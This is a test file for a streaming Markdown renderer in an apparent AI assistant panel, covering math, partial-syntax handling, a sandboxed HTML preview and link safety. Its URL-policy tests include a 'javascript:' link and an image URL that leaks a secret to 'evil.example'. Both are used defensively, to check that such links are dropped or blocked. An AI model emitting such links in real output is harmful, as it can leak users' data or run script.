import type { Components } from "react-markdown";

import { fireEvent, screen } from "@testing-library/react";

import "@testing-library/jest-dom/vitest";

import { describe, expect, it } from "vitest";

import { Markdown } from "./markdown";
import { fakeClient, renderWithAssistant } from "./testing";

describe("streaming markdown", () => {
  it("renders block-split prose completely", () => {
    const { container } = renderWithAssistant(
      <Markdown text={"# 标题\n\n第一段。\n\n第二段带 **加粗**。"} />,
      fakeClient()
    );

    expect(screen.getByRole("heading", { name: "标题" })).toBeInTheDocument();
    expect(screen.getByText("第一段。")).toBeInTheDocument();
    expect(container.querySelector("strong")).toHaveTextContent("加粗");
  });

  it("renders display math split by a blank line as one formula", async () => {
    const { container } = renderWithAssistant(
      <Markdown text={"$$\na = 1\n\nb = 2\n$$"} />,
      fakeClient()
    );

    // KaTeX loads with the first formula.
    expect(await screen.findByText((_content, element) => element?.classList.contains("katex-display") ?? false)).toBeInTheDocument();
    expect(container.querySelectorAll(".katex-display")).toHaveLength(1);
    expect(container.textContent).not.toContain("$$");
    // A wide formula pans inside a ScrollArea.
    expect(container.querySelector(":scope .drawboy-math-display .katex-display")).not.toBeNull();
  });

  it("reads single dollars as currency, not math", () => {
    const { container } = renderWithAssistant(
      <Markdown text="The fee is between $5 and $10." />,
      fakeClient()
    );

    expect(container.textContent).toContain("between $5 and $10");
    expect(container.querySelector(".katex")).toBeNull();
  });

  it("renders inline $$ math through KaTeX", async () => {
    const { container } = renderWithAssistant(
      <Markdown text="能量守恒：$$E = mc^2$$。" />,
      fakeClient()
    );

    expect(await screen.findByText((_content, element) => element?.classList.contains("katex") ?? false)).toBeInTheDocument();
    expect(container.textContent).toContain("能量守恒");
  });

  it("hides a bare trailing opener but keeps closers and code content", () => {
    // A dangling opener whose content has not arrived: hidden.
    const opener = renderWithAssistant(<Markdown live text="强调即将出现**" />, fakeClient());

    expect(opener.container.textContent).not.toContain("**");

    // A completed pair whose closer sits at the very end: intact.
    const closer = renderWithAssistant(<Markdown live text="这里是**加粗**" />, fakeClient());

    expect(closer.container.querySelector("strong")).toHaveTextContent("加粗");

    // Inside a streaming code fence, ** is code content — untouched.
    const fence = renderWithAssistant(<Markdown live text={"```py\nx = 2**"} />, fakeClient());

    expect(fence.container.querySelector("code")).toHaveTextContent("x = 2**");
  });

  it("self-heals unterminated inline syntax only while live", () => {
    const { container, rerender } = renderWithAssistant(
      <Markdown live text="这里有**加粗片段" />,
      fakeClient()
    );

    // Live: remend completes the bold, so no naked asterisks flash by.
    expect(container.querySelector("strong")).toHaveTextContent("加粗片段");
    expect(container.textContent).not.toContain("**");

    // Settled malformed text renders verbatim — no silent rewriting of final content.
    rerender(<Markdown live={false} text="这里有**加粗片段" />);
    expect(container.textContent).toContain("**加粗片段");
  });

  it("never re-renders settled blocks while the tail streams", () => {
    let headingRenders = 0;
    const probe: Components = {
      h1: ({ children }) => {
        headingRenders += 1;

        return <h1>{children}</h1>;
      }
    };

    const { rerender } = renderWithAssistant(
      <Markdown live components={probe} text={"# 稳定标题\n\n正在生成的段落"} />,
      fakeClient()
    );
    const settled = headingRenders;

    rerender(<Markdown live components={probe} text={"# 稳定标题\n\n正在生成的段落，又流出了更多文字"} />);
    rerender(<Markdown live components={probe} text={"# 稳定标题\n\n正在生成的段落，又流出了更多文字。\n\n新的一段。"} />);

    expect(screen.getByText("新的一段。")).toBeInTheDocument();
    expect(headingRenders).toBe(settled);
  });

  it("resolves reference-style links across blocks", () => {
    renderWithAssistant(
      <Markdown text={"See [the docs][1].\n\nMore prose.\n\n[1]: https://example.com/docs"} />,
      fakeClient()
    );

    expect(screen.getByRole("link", { name: "the docs" })).toHaveAttribute("href", "https://example.com/docs");
  });
});

describe("the HTML preview", () => {
  it("runs only on request, and closes a preview that navigates away", () => {
    const { container } = renderWithAssistant(
      <Markdown text={"```html\n<p>hello</p>\n```"} />,
      fakeClient()
    );

    expect(container.querySelector("iframe")).toBeNull();
    fireEvent.click(screen.getByRole("button", { name: "Preview (sandboxed)" }));

    const frame = container.querySelector("iframe") as HTMLIFrameElement;

    expect(frame).toHaveAttribute("sandbox", "allow-scripts");
    expect(frame.getAttribute("srcdoc")).toContain("default-src 'none'");

    // The snippet's own load, then a navigation away.
    fireEvent.load(frame);
    expect(container.querySelector("iframe")).not.toBeNull();
    fireEvent.load(frame);

    expect(container.querySelector("iframe")).toBeNull();
    expect(screen.getByText("The preview tried to open another page and was closed.")).toBeInTheDocument();
  });
});

describe("the URL policy", () => {
  it("opens links outside the panel without the opener or the referrer", () => {
    renderWithAssistant(
      <Markdown text={"[external](https://example.com) and a note[^1].\n\n[^1]: The note."} />,
      fakeClient()
    );

    const external = screen.getByRole("link", { name: "external" });

    expect(external).toHaveAttribute("target", "_blank");
    expect(external).toHaveAttribute("rel", "noopener noreferrer nofollow");

    // An in-document anchor stays in place.
    const footnote = screen.getByRole("link", { name: "1" });

    expect(footnote).not.toHaveAttribute("target");
  });

  it("drops script URLs", () => {
    renderWithAssistant(<Markdown text="[click](javascript:alert(1))" />, fakeClient());

    expect(screen.getByText("click").getAttribute("href") ?? "").not.toContain("javascript");
  });

  it("keeps remote images from loading unless the host allows them", () => {
    const text = "![chart](https://evil.example/leak?d=secret)";
    const blocked = renderWithAssistant(<Markdown text={text} />, fakeClient());

    expect(blocked.container.querySelector("img")).toBeNull();

    const link = screen.getByRole("link", { name: /chart/ });

    expect(link).toHaveAttribute("href", "https://evil.example/leak?d=secret");
    expect(link).toHaveAttribute("rel", "noopener noreferrer nofollow");
    blocked.unmount();

    const allowed = renderWithAssistant(<Markdown text={text} />, fakeClient(), {
      markdown: { allowImage: url => url.startsWith("https://evil.example/") }
    });
    const image = allowed.container.querySelector("img");

    expect(image).toHaveAttribute("src", "https://evil.example/leak?d=secret");
    expect(image).toHaveAttribute("referrerpolicy", "no-referrer");
  });
});
